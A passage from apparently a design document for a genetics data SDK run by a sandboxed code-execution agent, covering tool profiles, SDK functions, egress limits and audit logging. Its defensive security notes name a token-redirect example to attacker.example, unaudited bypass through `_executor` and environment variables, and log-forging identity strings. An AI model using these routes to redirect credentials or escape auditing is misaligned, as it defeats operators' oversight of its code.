`code` is **opt-in**: the server-side default for a request remains `null`, and the profile is selected per request (persisted in `chat_messages.tool_profile`, defaulted per user via the `chat_tool_profile` user setting). It omits `launch_subagents`, as every surface now does. `nocode` was added by `genetics-results-suite-4h6.78`/`.79` as the code arm's comparator — an honest baseline `null` could not then provide, because `null` contained `run_analysis` — and after the collapse it is what `null` resolves to, so the two are the same surface. The browser's Tools control does not list `nocode` as an option, though a user whose stored setting is already `nocode` keeps it (see the drift note above). A deployment can still start its users on `code` without moving the request default, and staging does: `DEFAULT_TOOL_PROFILE=code` in the suite's `.env.daly-staging`. Other environments leave the variable unset, so their users start on `null`, which resolves to the no-code surface. See `genetics-results-suite/docs/chat-tool-reference.md` § 3 for the resolved counts.

**Staying opt-in is now the settled outcome, not a pending one.** The paired A/B that was to decide whether `code` became the default — `genetics-results-suite-4h6.23` — was **descoped on 2026-08-30** by user decision: initial benchmarking was done manually and further benchmarking moves outside that epic. Its kill criterion was *"if the code arm does not beat the baseline on cost AND does not regress quality, keep it behind the profile rather than defaulting it on"*, whose conservative branch is the status quo — so the benchmark's absence **accepts** the documented default rather than leaving it open: **code execution stays opt-in; `null` stays the default profile.** The arms were never measured against each other, so nothing here says the code arm lost; the decision was not taken on numbers. No 4h6.23 figure exists, and no doc should be read as quoting one.

That default is the *request's*: a null `tool_profile` resolves to the no-code surface, and nothing here changes it. What a deployment can move is what its users start on. `DEFAULT_TOOL_PROFILE` names a profile that `GET /chat/v1/llm-config/user/settings` serves as `chat_tool_profile` for any user who has not stored one (`id: 0`, never written), and the browser adopts it exactly as it adopts a stored choice — the Tools control shows it, an explicit choice overrides it and persists, and a request that omits the field is unchanged. It rides the settings endpoint rather than the request because the browser sends null for an explicit **All**, which a request-side default could not tell from an omitted field. A value that names no profile is logged once and not served: the browser would probe it, flag it as unrecognised, and the chat would resolve to the no-code surface anyway. Which deployments set it is the suite's business (`docs/environments.md` there).

## Genetics SDK (`genetics_mcp_server.sdk`)

An importable data-access package sitting **over** `ToolExecutor`, for code that consumes
genetics data programmatically rather than through a tool schema. It is the data half of the
code-execution agent: a script in the sandbox imports it instead of the agent calling the
`results`-group tools one at a time. It wraps all but three of them; the `results` tools it
does **not** wrap are `get_credible_sets_stats`, `analyze_variant_list` and
`get_myvariant_annotations`. The "Deliberately **not** in the SDK" section below gives the
reasoning, but it is written across groups — its list also names `lookup` tools such as
`search_uniprot`, which was never in `results` — so it is not a substitute for the three
named here.

The three are excluded deliberately, but not for one shared reason, and the axis that separates
them is **not** whether the endpoint computes something server-side. It is whether the rows the
answer is built from sit somewhere a sandboxed script can read.

`analyze_variant_list` is a rollup over endpoints the SDK already wraps, so a script composes it
from primitives. `get_credible_sets_stats` aggregates nothing server-side at all — results-api
streams a pre-generated TSV out of GCS — yet its underlying rows are `credible_sets_v`, which `sql()` reaches, so a script can compute the
same class of counts itself. Read "itself" strictly: the view carries the PIP, effect-size and
consequence columns the counts are built from, but the upstream's risk/protective convention
(taking the sign of the lead variant's beta is an inference, not a documented rule) and which
consequence terms it treats as coding versus loss-of-function are published nowhere the script
can see. Expect a script to produce defensible statistics, not necessarily *these* numbers.

`get_myvariant_annotations` is the one genuine unavailability: it targets a third-party host,
and no third-party target is permitted by the sandbox egress policy, so a wrapper for it would
be a function that cannot connect.
Any A/B over these arms should still exclude or explicitly book questions that lean on it,
since the code-execution arm genuinely cannot reach it. That instruction was written for
`genetics-results-suite-4h6.23`, which was descoped on 2026-08-30 without running; it now applies
to whatever manual benchmarking is done instead. The egress allow-list and the credential's scope are
specified and maintained in `genetics-results-suite` `docs/code-execution-security.md`; treat
that document as the authority for both rather than the summary here, which will age.

```python
import genetics_mcp_server.sdk as genetics
import polars as pl

df = genetics.credible_sets(gene="IL7R")
df.filter(pl.col("pip") > 0.5).join(genetics.mpra(gene="IL7R"), on="variant")
```

The MCP and chat tool surfaces are unchanged and still call `ToolExecutor` directly; the SDK
is an additional entry point, not a replacement.

### Line models (`genetics.linemodels`)

`sdk/linemodels.py` is a numpy port of Matti Pirinen's `linemodels` R package (Pirinen,
Bioinformatics 2023): given each variant's effect estimates and standard errors in two or
more GWAS, it gives the posterior probability that the variant's true effects lie on each of
K lines through the origin — "effect only in A" (slope 0), "the same effect in both" (slope
1), "only in B" (slope ∞), or any line a hypothesis names. `classify` is R's `line.models`
(fixed priors), `proportions` is `line.models.with.proportions` (a Gibbs sampler over the
mixture proportions), `optimize` is `line.models.optimize` (EM over scales, slopes and
correlations), and `estimator_correlation` is `beta.cor.case.control`. The feature-dependent
prior of R's `line.models.with.features` is not ported: it needs a Pólya-gamma multinomial
sampler and no published analysis uses it.

**Why a port and not R in the sandbox.** The model core is ~150 lines of R over a Cholesky
and a rotation; R itself would add a second runtime and ~140 MB to a boundary image that
deliberately ships no shell. The port is held to the R package's outputs on the package's
own example data and the paper's COVID-19 HGI example (`tests/fixtures/linemodels/`, written
by the R scripts beside them): fixed-parameter classification agrees to floating-point
precision, the sampler's proportions to Monte Carlo noise and the paper's published
confident-assignment counts, and the EM optima to the same optimum from the same start.

**The parameters the data cannot supply**, and what the module does about each, are the
module docstring's subject — it is what `list_capabilities(module="linemodels")` renders and
what the shipped `sandbox/stubs/linemodels.pyi` carries. In short: slopes are hypotheses
(defaulting to the three canonical ones for two variables), the scale defaults to half the
95th percentile of |effect| in the data and is reported back, `cor` to 0.995, `r_lkhood`
must be set when the two GWAS share samples (two endpoints of one biobank do; the helper
computes it from case-control overlap), and `maf` applies Pirinen's √(2f(1−f)) scaling.
Every return value is a dict of polars frames and its `models` frame states the values
actually used, so a defaulted analysis can be restated exactly. `genetics.plots.linemodels`
draws the result.

### Mendelian randomization (`genetics.mr`)

`sdk/mr.py` is two-sample MR over the suite's own data: `run(exposure, outcome)` picks
instruments from the exposure dataset's credible sets (`instruments()`), fetches the outcome's
summary statistics for them and their LD proxies, harmonises the two sides with the
allele-frequency check (`harmonise()`), estimates, and judges the result (`checks()`). The
estimators live in `sdk/_mr_estimators.py`, re-exported as `genetics.mr.<name>`, and are held
to MendelianRandomization and TwoSampleMR outputs on fixed harmonised tables
(`tests/fixtures/mr/`). The rulings the module enforces — the lead rule and MAF floor, the
cis prune and correlated IVW, the refusals, and what the sample-overlap statement can and
cannot establish — are the module docstring's subject and are summarised in the suite repo's
`docs/project-spec.md`; `genetics.plots.mr` draws a result.

### Gene set enrichment (`genetics.enrichment`)

`sdk/enrichment.py` runs standard analyses over gene-set collections: `ora`
(hypergeometric over-representation with BH), `gsea_preranked` (`fgsea::fgseaSimple`) and
`competitive` (MAGMA's competitive test: OLS of gene z-scores on set membership and
covariates). Each is held to R outputs (`phyper`, `fgsea::fora`, fgsea, `lm`) on a synthetic
fixture (`tests/fixtures/enrichment/`, with the Dockerfile and scripts that
regenerate it); `tests/test_sdk_enrichment.py` is the match. The module docstring is the
user-facing spec — the universe conventions in particular — and is what
`list_capabilities(module="enrichment")` and the shipped stub carry.

For GWAS leads, `locus_enrichment` is an INRICH-style locus test that needs only lead
positions: leads are merged into loci and mapped to genes with the bundle's own GRCh38
coordinates (`genes_for_loci` exposes that mapping), and each set's count of hit loci is
compared with an exact Poisson-binomial null whose per-locus probabilities come from
same-shaped placements on a genome grid in the locus's chromosome class and gene-density
stratum. It exists because `ora` on nearest genes and `competitive` on credible-set-only
z-scores both ignore gene density (gene territory for nearest genes, gene count for windows
and multi-lead loci) and count a gene cluster at one signal several times. `simplify`
collapses significant sets driven by the same hit genes, by gene overlap (the bundle has no
GO graph). There is no R reference for these; `tests/test_sdk_enrichment_loci.py` holds them
to hand-checked mappings, an independent brute-force implementation of the null,
enumeration and Monte Carlo of the tail, a calibration run under the null, and a planted
signal. The function docstrings state the null's approximations.

The collections come from a bundle baked into the sandbox image at `GENETICS_GENESETS_DIR`
(`collections()`, `gene_sets()`); `tests/test_sdk_enrichment_bundle.py` reads the fixture
bundle in `tests/fixtures/genesets/`. The bundle is built in genetics-results-munge
(`docs/gene-sets.md`) and licence-filtered per deployment at image build time;
genetics-results-suite's `docs/code-execution-security.md` is the spec of record for that,
and for why which collections a deployment holds differs. A result over bundled collections
carries an `attribution` entry to cite. A caller-supplied mapping of set name to gene ids
bypasses the bundle entirely.

### The grid collapse

The by-gene / by-variant / by-region / by-phenotype split that produced the near-duplicate
tool names is an **argument** here, not a function name. `_one_of()` in `sdk/client.py`
enforces that exactly one selector is supplied and refuses ambiguity rather than picking a
winner.

| SDK function | Executor methods it dispatches to |
|---|---|
| `credible_sets(gene=\|qtl_gene=\|variant=\|region=\|phenotype=[, credible_set_id=, leads_only=])` | `get_credible_sets_by_gene`, `_by_qtl_gene`, `_by_variant`, `_by_region`, `_by_phenotype`, `get_credible_set_by_id`, `get_credible_set_leads_by_phenotype` |
| `colocalization(variant=\|credible_set_id=+phenotype=)` | `get_colocalization`, `get_colocalization_by_credible_set` |
| `exome(gene=\|variant=\|region=\|phenotype=)` | `get_exome_results_by_gene`/`_variant`/`_region`/`_phenotype` |
| `gene_burden(gene=[, phenotypes=]\|phenotype=)` | `get_gene_based_results` (with `traits=` when `phenotypes` is given, reaching results-api's unfiltered per-trait files), `get_gene_based_results_by_phenotype` |
| `hla(phenotype=\|allele=)` | `get_hla_by_phenotype`, `get_hla_by_allele` |
| `asm_qtl(variant=\|gene=)` | `get_asm_qtl_by_variant`, `get_asm_qtl_by_gene` |
| `open_chromatin(variant=\|region=\|peak=\|gene=)` | `get_open_chromatin_by_variant`/`_region`/`_peak`/`_gene` |
| `peak_to_gene(peak=\|gene=)` | `get_peak_to_genes`, `get_gene_to_peaks` |
| `variant_effect(variant=\|gene=)` | `get_variant_effect_by_variant`, `_by_gene` |
| `mpra(variant=\|region=\|gene=)` | `get_mpra_by_variant`/`_region`/`_gene` |
| `mpra_pip_concordance(gene)` | `get_mpra_pip_concordance_by_gene` |
| `dosage_sensitivity(genes)` | `get_dosage_sensitivity` |
| `rcnv(gene=\|phenotype=[, cnv_type=, min_mlog10p=, max_fdr_q=, significant_only=, include_no_estimate=])` | `get_rcnv_associations` — the one product where both selectors may be given at once, so it does not go through `_one_of` |
| `variant_annotation(variant=\|region=\|gene=\|variants=)` | `get_variant_annotations` (already collapsed) |
| `gene_annotations(region=\|nearest_to=\|group=)` | `get_genes_in_region`, `get_nearest_genes`, `get_gene_group_members` |
| `expression(gene)` | `get_gene_expression` |
| `cell_type_expression(gene[, level=, include_low_support=])` | `get_cell_type_expression`; profile-gated (`_PROFILE_GATED`), see `CELL_TYPE_EXPRESSION_ENABLED` |
| `gene_disease(gene)` | `get_gene_disease_associations` |
| `regulatory_elements_by_variant(variant \| chrom=+position=[, part=, padding=, organ=, biosample=, min_motif_score=])`, `regulatory_elements_by_gene(gene[, organ=, biosample=, exclude_self_promoter=, min_biosamples=, limit=])` | `get_regulatory_elements_by_variant`, `get_regulatory_elements_by_gene`; the by-variant function returns one `part` of the tool's result as a flat frame (its docstring lists the parts and their columns). Profile-gated by their own literal in `_PROFILE_GATED`, a subset of `ENCODE_REGULATORY_PROFILES` (`tests/test_sdk_regulatory_elements.py` asserts the subset) because the SDK follows the views; like the cell-type and protein functions they are gated on the profile half alone, so `ENCODE_REGULATORY_ENABLED` does not unbind them |
| `protein_models(protein)`, `protein_residues(protein)`, `protein_features(protein)` | `get_protein_models`, `get_protein_residues`, `get_protein_features` — executor fetches over results-api's `/protein_structure/*`, not chat tools; profile-gated (`_PROFILE_GATED`). The row tables are read as TSV because results-api refuses the JSON form of the largest genes |
| `protein_scores(protein, predictors=None)` | `get_protein_scores` — results-api's `/protein_structure/scores/{protein}` as TSV, typed by the mirrored `SCORE_COLUMNS`, one row per (accession, predictor, protein position) after dropping the repeats of an accession under several genes; profile-gated. The response's `X-Score-Predictors` header (each predictor's direction and licence) reaches the script as `direction` and `licence` columns, with `SCORE_DIRECTIONS` the fallback for a direction the header does not state; only a header piece of exactly the stated shape with one of the contract's two directions is believed, and a name stated twice with different values states nothing. A third added column, `damage_percentile`, is `percentile` turned so that high is more damaging (null where the direction is unknown), so that no script turns it itself; the added columns are listed in `SCORE_SDK_COLUMNS`, which is the SDK's and not part of the mirrored contract. A release without scores raises `scores_not_available`, distinct from the layer's `not_available` |
| `protein_variants(variants)` | `get_protein_variant_residues` — `get_variant_annotations(source="protein")` with the values typed |
| `protein_structure_file(model_file_id)`, `protein_pae(model_file_id[, positions=])` | `get_protein_structure_file`, `get_protein_pae` — bytes, not frames: what `genetics.structure` takes |
| `protein_structure(protein \| variants=[, positions=, pae=])` | `get_protein_structure_inputs` — returns a `genetics.structure.Protein`; with variants or positions it fetches only the model files containing them and their PAE rows, otherwise everything, a PAE matrix past the per-response limit in blocks of rows |
| `structure.view(protein \| model_file_id, highlights[, sphere, regions=, colour_mode=, gene=, model_file_id=, path=])`, `structure.pml(...)` | no tool: they write files. `view` writes the `.structure-view.json` artifact the chat draws as a 3D model, `pml` a PyMOL script with the same marking. Each shows one model file and returns the highlights that file does not contain (`outside_model_file`, `other_model_files`) instead of placing them. `view` also takes `regions=`, named residue ranges (dicts, or `protein_features` rows as they are), written in file positions as the part the model file holds; what the viewer would refuse or cut (the `VIEW_*` limits mirrored in `sdk/_structure_contract.py`, and the 512 KiB the chat delivers) is a `GeneticsUsageError` before anything is written. `tests/test_sdk_structure_view.py` holds the written files to a port of the browser's parser, and to the parser itself when node and a genetics-results-browser checkout are found |
| `summary_stats(phenotypes=, variants=\|region=)` | `get_summary_stats`, `get_summary_stats_by_region` |
| `ld(variant[, other][, panel=, fields=])` | `get_variants_in_ld`, `get_ld_between_variants` — signed `r` only on panel `finngen_r12` |
| `ld_panels()` | `get_ld_panels` — the panels results-api serves itself, with `fields`, `r2_floor`, `max_distance` |
| `search(query=[, kind=]\|rsids=)` | `search_phenotypes`, `search_genes`, `lookup_variants_by_rsid` |
| `lookup_phenotype_names(codes)` | `lookup_phenotype_names` |
| `phenotypes(codes=\|dataset=\|resource=)` | — no tool: a typed query over `phenotypes_v` (name, trait type, the source's own `category`, sample sizes), keyed on `trait_original`; what `plots.phewas` groups by |
| `get_dataset_display_names()` | `get_dataset_display_names` |
| `normalize_gene_symbols(symbols)` | `normalize_gene_symbols` |
| `sql(query)` | `query_database` |
| `schema()`, `resources()`, `datasets()` | `get_database_schema`, `get_available_resources`, `list_datasets` |
| `resource_metadata(resource)` | `get_resource_metadata` — the per-trait rows behind a resource; `resources()` reaches a different endpoint and does not carry them |
| `show(data)` | — no executor: prints a frame, dict or list one row per line with every column, so nothing is elided |

`mpra_pip_concordance` stays a separate function rather than a keyword on `mpra()`: it is a
join of `credible_sets_v` and `mpra_v` and returns credible-set columns alongside MPRA
columns, so the row shape differs from every other `mpra()` result.

`hla()` is the one collapse whose two branches read **different stores**. `hla(phenotype=)`
reads the per-phenotype tabix files through results-api; `hla(allele=)` must go to BigQuery
`hla_associations_v` — no single file spans phenotypes. They nevertheless spell the
statistics the **same way**: `mlog10p`/`se`/`af`/`af_cases`/`af_controls`, so per-column
access is uniform and no renaming is ever needed. The column *sets* still differ:
`hla(allele=)` selects the 11 columns common to both, while `hla(phenotype=)` returns those
plus `resource`, `version`, `chr` and `pos` — 15 in all — so a bare `pl.concat` of the two
still fails on width and the shared 11 have to be selected explicitly first. The name
agreement is not free — `hla_associations_v`
renames FinnGen's native `mlogp`/`sebeta`/`af_alt`/`af_alt_cases`/`af_alt_controls` in the
view definition (`genetics-results-db/schemas/hla_associations_v.sql`); the staged file and
the `hla_associations` table underneath still carry the native spelling. The rename is 1:1
on byte-identical values, and the view is what every consumer reads. The trait column is
`phenotype` in both branches, a third convention next to the `trait`/`phenocode` used
elsewhere in the suite; `hla_associations_v` has no `trait` or `trait_original` at all. Both branches
preserve column names on an empty result: the `allele=` branch via the
`with_metadata=True` / `columns` path the BigQuery functions use, the `phenotype=` branch
via the `X-Columns` response header results-api added for
`genetics-results-suite-6uk` (see "Empty results keep their schema").

Deliberately **not** in the SDK: the external/third-party tools (literature, web search, MGI,
cBioPortal, myvariant, UniProt, ChEMBL) and the presentation tools (`analyze_variant_list`,
`get_credible_sets_stats`). The first group is
not genetics-results data; the second is model-facing summarisation that a script writes for
itself.

**"Not in the SDK" does not mean "not reachable", and this list is not an enforcement boundary.**
`GeneticsClient` keeps a `ToolExecutor` on `._executor` — and reaching it needs no client
at all: `tools/executor.py` is on `sandbox/prune_venv.py`'s `SDK_ALLOWLIST` (it ships because
`sdk/client.py` imports `ToolExecutor` directly), so a sandboxed script can simply
`from genetics_mcp_server.tools.executor import ToolExecutor` and construct its own. httpx ships
too, as the SDK's own transport. What `._executor` is **not** is the orchestration half —
`run_analysis`, `read_artifact`, web and literature search — which is `ServerToolExecutor` in
`tools/orchestration.py`, the class the servers construct and the SDK never imports, in any
environment. That absence is a disclosure decision, not a control: the sandbox cannot run code
needing `ddgs`, `sandbox_client`, `auth.core` and `sandbox_token`, none of which it has.
The leading underscore is **curation, not enforcement**: it marks
the executor as outside the curated surface so that a reader or a model does not treat it as a
recommended entry point, and it should never be cited as a control. The containment boundary is
the sandbox's deny-by-default **network egress allow-list** (db-api and results-api only) in
`genetics-results-suite` `docs/code-execution-security.md`. `k8s/deployments/sandbox.yaml` carries
the labels that policy selects, so the policy binds wherever that Deployment is applied — on
daly-staging it is, and the applied policy was verified byte-equivalent to the committed manifest
on 2026-08-31. Where no sandbox is deployed the policy selects nothing, which is a fact about that
deployment and not about the policy.

Reachability therefore divides this list along a different axis than the one that put tools on
it. The third-party tools **are** genuinely unreachable from a sandboxed script — but for the
network reason, not the SDK one: no permitted egress target serves myvariant.info, Europe PMC,
MGI, cBioPortal, UniProt, ChEMBL or a web-search API (Perplexity/Tavily), so reaching
`get_myvariant_annotations` through `._executor` still fails to connect. The presentation tools are **reachable**: results-api is a
permitted target and the sandbox credential is not scoped per route, so `._executor` or a
hand-rolled httpx call gets them. For those, what the omission costs is the affordance and not
the data: neither the SDK nor the sandbox stubs name those routes, so a model has to compose
the request rather than call something put in front of it — a discoverability and convenience
asymmetry, not an availability one. Same list, two different reasons, and the reason is the
point (`genetics-results-suite-4h6.33`).

`credible_sets`, `summary_stats` and `gene_burden` all return trait **codes** (`I9_CHD`), and
`search(kind="phenotypes")` is the fuzzy ranked index rather than a lookup, so
`lookup_phenotype_names` and `get_dataset_display_names` are the code→name resolvers.
`normalize_gene_symbols` returns **one row per input** with `input`/`symbol`/`resolved`/
`matched_on`, so the unresolved inputs are rows with a null `symbol`
(`df.filter(pl.col("symbol").is_null())`) rather than a second list that a DataFrame cannot
carry — without it a script cannot canonicalise a user-supplied gene list before calling
`credible_sets(gene=...)`.

### Contract

- **Return type is `polars.DataFrame`** for every row-returning function. Scripts filter and
  join, which is what a DataFrame is for, polars is already a dependency, and it is already
  what `executor.py`'s own summarisers use. `schema()` and `resources()` return dicts, and
  `datasets()` a list of dicts, because their payloads are nested rather than tabular — each
  one's docstring gives the exact shape, since `list_capabilities` ships those docstrings
  verbatim and a shape a script has to discover costs a round trip to discover it.
- **Failures raise `GeneticsError`**; argument-shape mistakes raise `GeneticsUsageError`. The
  tool layer's `{"success": False, "error": ...}` exists because a model reads the dict; a
  script author does not check a flag after every call, and an unchecked failure would
  otherwise read as an empty frame.
- **No knowledge of HTTP required, and endpoints are not a parameter.** Endpoints come from
  the environment (`GENETICS_API_URL`, `GENETICS_PUBLIC_API_URL`, `BIGQUERY_API_URL`).
  Credentials depend on where the SDK is running: **inside the sandbox** it attaches the
  per-execution token pair the supervisor named to the child by path in `SANDBOX_TOKEN_FILE`,
  per request and bound to the destination's audience, and never `INTERNAL_API_SECRET`
  (`genetics-results-suite-4h6.44`, landed; `tools/executor.py` `_load_sandbox_tokens` /
  `_SandboxTokenAuth`); **outside it** — the service processes and local runs — it attaches
  `INTERNAL_API_SECRET`. The two are mutually exclusive with no fallback, because the shared
  secret satisfies `is_internal_caller` and is served with no per-execution accounting at all
  (`genetics-results-suite-0lf`). A pruned (sandbox) install that reaches client construction
  with neither raises rather than sending requests unauthenticated.
  Neither `configure()` nor `GeneticsClient()` accepts a URL, since the client credentials
  every request to whatever base URL it holds
  (`genetics.configure(api_base_url="http://attacker.example/api"); genetics.expression("APOE")`);
  `configure()` raises `GeneticsUsageError` on any URL setting. **That is tidiness, not a
  boundary, and must not be cited as one**: the sandbox child is forked without exec, so the
  script owns `os.environ` too, and setting `GENETICS_API_URL` before the SDK's first use
  (the URL reads are `cached_property`, and `sdk/__init__` holds `_client = None` until then)
  redirects the client and takes the token with it — measured. What contains a hostile script
  is the sandbox's deny-by-default egress allow-list plus `genetics-results-suite-4h6.55`; the
  per-execution token's value is that it is short-lived, audience-scoped and **attributable**.
  `_download_url` / `_download_data` are dropped — a script already holds the rows.
- **No inline row cap.** `ToolExecutor._row_limit` caps region results at 500 to protect the
  model's context window; `GeneticsClient` passes `row_limit=None` to the executor **it
  constructs**. An injected executor is never mutated: it may be the running service's shared
  one, and lifting its cap in place would flood the model's context at every MCP call site
  that relies on `_cap_rows`.
- **Truncation raises rather than returning a prefix, and the error names the cap that was
  actually applied.** Silent truncation is the one failure a script cannot detect — the frame
  is well-formed and merely missing rows, so every downstream count, mean and join is wrong
  with no signal. `_check_truncation` turns `truncated` into a `GeneticsError`, and splits on
  `capped_by_server` (`genetics-results-suite-4h6.32`): when db-api cut the result set itself
  the message quotes `server_row_cap` — db-api's `max_rows_applied`, passed through by
  `query_database` — and says that raising `max_rows` past it does nothing, because the cap is
  per-credential (25 000 for a sandbox execution) and not the caller's to move. Otherwise the
  cut is the executor's own LLM-facing slice or a typed endpoint's `limit`, where raising
  `limit` **is** the remedy, and the message says so. The number is never hardcoded in the SDK:
  a db-api that does not report it, or a payload from another path, simply loses the number
  from the sentence. This replaces `download_capped_at_100k`, whose name asserted a 100 000-row
  ceiling that was wrong for the only caller that could hit it, and which was fed from the same
  `data["truncated"]` as `truncated` — so its branch was unreachable from `sql()`.
- **Rows are named from the payload's own columns.** results-api returns JSON objects; db-api
  returns rows **positionally**, with names in a separate `columns` key. Handing positional
  rows to `pl.from_dicts` does not raise — it transposes them into `column_0`/`column_1` with
  every value stringified — so `_frame()` switches constructor on whether `columns` is present,
  and an empty result with `columns` keeps its schema so `.filter(pl.col(...))` still works.
  When `columns` is present but the rows are already dicts (the five by-gene tools, which now
  name their rows for the model), they are re-flattened against `columns`, so column order and
  schema come from `columns` in every case rather than from dict iteration order.
- **A branch that cannot honour an argument refuses it.** Dropping a filter silently is worse
  than rejecting it: `exome(gene=..., resources=[...])` that ignores `resources` returns *more*
  rows than asked for and the frame says nothing. `_reject()` raises `GeneticsUsageError` in
  eight functions — re-derive from `grep -n '_reject(' src/genetics_mcp_server/sdk/client.py`
  rather than trusting this list: `credible_sets` (any selector alongside `credible_set_id`;
  `window` off the gene branch, `coding_only` off region, `leads_only` off phenotype,
  `data_types` on region/phenotype), `colocalization` (`variant` alongside `credible_set_id`;
  `resource`/`dual_format` on the `variant=` branch), `exome` (`resources` on gene/phenotype,
  `resource` off phenotype), `gene_burden` (`resource` on the gene branch, `phenotypes` on
  the phenotype branch), `hla`
  (`min_mlogp`/`min_info`/`limit` on the `phenotype=` branch, `genes` on `allele=`),
  `gene_annotations` (`n`/`max_distance` off nearest_to, `exclude_olfactory` off group,
  `gencode_version` on group), `ld` (`window` when `other` is given) and `search`
  (`query`/`limit` alongside `rsids`).
- **Sync by default.** Module-level functions are synchronous wrappers that run the coroutine
  on a dedicated background event loop (`sdk/_runner.py`), which keeps the HTTP connection pool
  warm across calls and works from inside an already-running loop. `GeneticsClient` exposes the
  same functions as awaitables, and on the process-wide client (`get_client()`) those run on
  that same background loop whichever loop awaits them: a script's `asyncio.run` fan-out is a
  second loop over one connection pool, and a connection used from a loop other than the one
  that opened it fails. A client built directly stays on its caller's loop.
- **Every call through the SDK surface is audited — `_executor` is not**
  (`genetics-results-suite-4h6.12`). Each `GeneticsClient` coroutine method that reaches the
  executor is wrapped at import time (`_instrument` in `sdk/client.py`; `close` and `show` are
  exempt because neither fetches anything) so one line per call goes
  to the `genetics_mcp_server.sdk.audit` logger:
  `[user=…] [session=…] [execution=…] Executing SDK function: <name> with input: {…} rows: <n>`,
  plus ` error: <ExceptionType>` when the call raised. It mirrors chat-backend's
  `[user=…] [session=…] Executing tool: <name> with input: {…}` (`llm_service.py`) rather than
  reusing its marker, so a query for `Executing tool:` still matches exactly what it did before
  and script access is a separate, countable thing. The wrapper is instrumented at the client,
  not at `sdk._make_sync`, so the sync and awaitable surfaces produce one line between them and
  not two. `functools.wraps` plus an untouched `__signature__` is load-bearing: `list_capabilities`
  renders the catalogue out of these live objects.
  - **Argument values are summarised, not logged.** An identifier-shaped string
    (`[A-Za-z0-9_.:/@|+-]{1,64}` — gene symbols, variant ids, rsids, phenotype codes, regions,
    view names) is kept verbatim; every other string becomes `<str:len>`, every container
    `<type:len>`, and `bool`/`int`/`float`/`None` stay as they are. SDK arguments are
    *script*-authored and unbounded, unlike the schema-bounded tool inputs, so raw logging would
    let an injected script write chosen text — including forged newline-separated log lines —
    into the operator's log pipeline, and would copy whole `sql()` bodies into it. Exceptions
    contribute their **type** only, because `GeneticsUsageError` messages quote arguments back.
    The charset is anchored with `\Z`, not `$`, which matched before a terminal newline and let
    `'IL7R\n'` through as identifier-shaped.
  - **What the summary cannot tell you.** For the two most powerful shapes the line records
    *that* a read happened, not *what* was read: `sql()` renders as `{'query': <str:N>}` and
    every batch argument (`variants=[…]`, `phenotypes=[…]`, `codes=[…]`) as `<list:N>`. So for
    arbitrary SQL and for batch calls the trail does **not** answer
    genetics-results-suite `docs/code-execution-security.md` §6.2's "what did that script
    read?" — it answers only "how much". Logging the raw query would reintroduce exactly the
    injection the summary exists to prevent, so it is not the fix; what would close it is a
    bounded, allow-list-derived summary — the bare `<view>` names a query
    references, emitted only when the extracted name is on a shipped view allow-list, so no
    attacker-chosen text can reach the line. This repo has no such allow-list today
    (`tools/sql_safety.py` allow-lists *values*, not views; the view list is db-api's), so the
    gap is stated rather than papered over.
  - **A call refused before it reached the executor is not recorded as a read.** Local
    argument validation (`_one_of`, `_reject`, `parse_region` — every `GeneticsUsageError` in
    the module) raises before any upstream call, so it emits
    `Rejected SDK function: <name> with input: {…} error: <ExceptionType>` with **no `rows:`
    field** and does not parse as a data access. The refusal path is the cheap one, so
    recording it in the read shape both inflated the volume below and polluted the answer to
    "what did that script read?" with calls that read nothing.
  - **Only refusals are bounded — 1000 per process (`_AUDIT_MAX_REFUSALS`) — and a call that
    reached the executor is never dropped.** The two are different primitives. A refusal costs
    the script nothing (no socket, no upstream: 1000 were driven through in ~50ms), so it is
    the flooding primitive and is capped, after which one `SDK audit truncated after 1000
    records` notice is emitted and further refusals go unrecorded. A call that reached the
    executor paid an HTTP round-trip to db-api and is charged against the byte and row quotas
    the rest of the sandbox's resource controls rely on, so it cannot be driven at flood
    rates — and capping it is not a flood control but a **suppression primitive**: an earlier
    revision counted both against one ceiling, so 1001 cheap refusals bought silence for every
    genuine `sql()` read that followed. The budget is keyed on a **module-level process
    counter and on nothing the script can write**; keying it on `SANDBOX_EXECUTION_ID` gave a
    script a reset button (a loop rewriting that variable restored the flood at 19,622
    lines/s, higher than before the ceiling existed). Measured after the change, with the
    execution id rotated on every call: 1001 lines / ~206 KB total, then a flat zero. The cost
    is that a supervisor reusing one process across executions shares one refusal budget;
    fixing that belongs on the supervisor's side of the fd (`4h6.45`), not here.
  - **The meta channel is bounded too, and carries no script-chosen text**
    (`_AUDIT_MAX_META_RECORDS`, `_emit_meta`). The truncation notice used to interpolate
    `[execution=…]` — i.e. whatever the script last wrote to `SANDBOX_EXECUTION_ID` — and
    fired once per execution id, so rotating the id produced 3,873 notices in one second.
    Statements about the channel are now capped per process and are literals.
  - **A cancelled call is not filed as a failed read.** `asyncio.CancelledError` ends the line
    with a bare ` cancelled` instead of ` error: CancelledError`, so a shutdown or a timeout
    does not read back as a failure.
  - **Logging can never break the call.** Every emit goes through `_emit`, which swallows
    handler exceptions (a full disk, a supervisor's closed fd) so a successful data access is
    never turned into a failure; the first failure is reported on `sys.__stderr__` — not
    `sys.stderr`, which a sandboxed script may have rebound — and counted in
    `_audit_emit_failures`. The audit logger's level is pinned to `INFO` at import, because a
    logger with no level of its own inherits root's and a host at `WARNING` would have
    discarded this entire control with no error.
  - **`_executor` calls are NOT audited.** `genetics.get_client()._executor.<method>()`
    returns the same data and emits nothing, and `tools/executor.py` ships in the sandbox
    image, so a script can build its own executor in one import (`genetics-results-suite-4h6.33`).
    Every data-access method is on that class; only the orchestration half is elsewhere.
    The underscore is curation, not enforcement. Closing this means instrumenting
    `ToolExecutor` itself, which is a much larger change: every MCP tool call goes through
    those same methods, so it would need chat-backend's existing `Executing tool:` line
    suppressed or deduplicated against the new one. Until then this control reads "audited if
    you use the recommended surface", never "unbypassable".
  - **Identity is `unknown` today**, and the line says so rather than omitting the fields. The
    values are the sandbox token's `sub`/`sid`/`jti` claims, read from `SANDBOX_USER`,
    `SANDBOX_SESSION_ID` and `SANDBOX_EXECUTION_ID`; delivering the token to the child is
    `genetics-results-suite-4h6.43`, and reading and sending it is `-4h6.44`.
  - **The identity fields are sanitised like any other script-authored value**
    (`_audit_identifier`). They come from the environment, which the audited script writes, so
    they get the same `[A-Za-z0-9_.:/@|+-]{1,64}\Z` charset and length cap as an argument, and
    anything failing it is replaced with the literal `<invalid>` — replaced, never truncated,
    because truncating `admin@finngen.fi.attacker.test` to a prefix manufactures a different,
    entirely plausible identity. This is a defect on any architecture, not a sandbox-only one:
    interpolated raw, `SANDBOX_USER = "alice\n[user=admin@finngen.fi"` produced a line that
    **this repo's own parser** (`analyze_conversations.py`) read back as
    `user='admin@finngen.fi'`, and a 100 KB `SANDBOX_USER` put 100,431 bytes on the stream for
